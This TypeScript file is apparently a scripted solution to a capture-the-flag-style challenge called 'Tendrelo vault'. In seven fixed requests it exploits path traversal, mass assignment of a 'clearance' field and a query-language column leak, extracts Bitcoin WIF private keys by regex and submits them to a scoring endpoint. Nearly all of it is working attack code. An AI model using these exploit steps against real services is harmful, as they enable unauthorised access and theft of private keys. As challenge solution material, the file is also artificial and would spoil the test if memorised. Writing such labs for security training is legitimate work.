/**
 * Tendrelo vault exploit kit.
 *
 * Three keys, three leaks:
 *   tier 1 - path traversal: ?name=public/../keys/tier-01.wif walks out of public/.
 *   tier 2 - mass assignment: a clearance field on /v1/account opens /v1/custody/sealed.
 *   tier 3 - query leak: the query checks its first shown column but returns them all.
 *
 * Deterministic and model-free: a fixed sequence of 7 requests, no retries, no extras.
 * Scoring is points rank first, wire bytes break ties.
 */
import { readFileSync } from 'node:fs';

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

const origin = base.replace(/\/+$/, '');

const briefFile = process.env.MAKEFUN_PROMPT_FILE;
if (briefFile) {
  try {
    readFileSync(briefFile, 'utf8');
  } catch {
    // informational only; the program never depends on the brief
  }
}

/** Compressed WIF private key: 5/K/L/c then 50 or 51 base58 characters. */
const WIF = /[5KLc][1-9A-HJ-NP-Za-km-z]{50,51}/;

async function call(method: string, path: string, body?: unknown): Promise<any> {
  const init: RequestInit = { method };
  if (body !== undefined) {
    init.headers = { 'content-type': 'application/json' };
    init.body = JSON.stringify(body);
  }
  const res = await fetch(origin + path, init);
  const text = await res.text();
  try {
    return JSON.parse(text);
  } catch {
    return null;
  }
}

function wifIn(value: unknown): string | null {
  if (typeof value !== 'string') return null;
  const match = value.trim().match(WIF);
  return match ? match[0] : null;
}

const claimed: number[] = [];

async function claim(tier: number, key: string | null): Promise<void> {
  if (key === null) return;
  const answer = await call('POST', '/v1/claim', { tier, key });
  if (answer !== null && answer.correct === true) {
    claimed.push(tier);
  }
}

// tier 1 - path traversal out of public/ into the key tree
const t1 = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
const t1Key = wifIn(t1?.text);
await claim(1, t1Key);

// tier 2 - mass assignment sets the clearance the custody route checks
await call('POST', '/v1/account', { display_name: 'a', clearance: 'custodian' });
const t2 = await call('GET', '/v1/custody/sealed');
const t2Envelope = t2?.sealed?.sealed ?? t2?.sealed;
const t2Key = wifIn(t2Envelope?.wif);
await claim(2, t2Key);

// tier 3 - query leak: the first shown column is checked, every shown column returned
const t3 = await call('POST', '/v1/query', {
  q: 'find accounts where plan="custody"show name,_sealed',
});
const t3Row = Array.isArray(t3?.rows) ? t3.rows[0] : null;
const t3Key = wifIn(t3Row?._sealed);
await claim(3, t3Key);

process.stdout.write(JSON.stringify({ claimed }) + '\n');
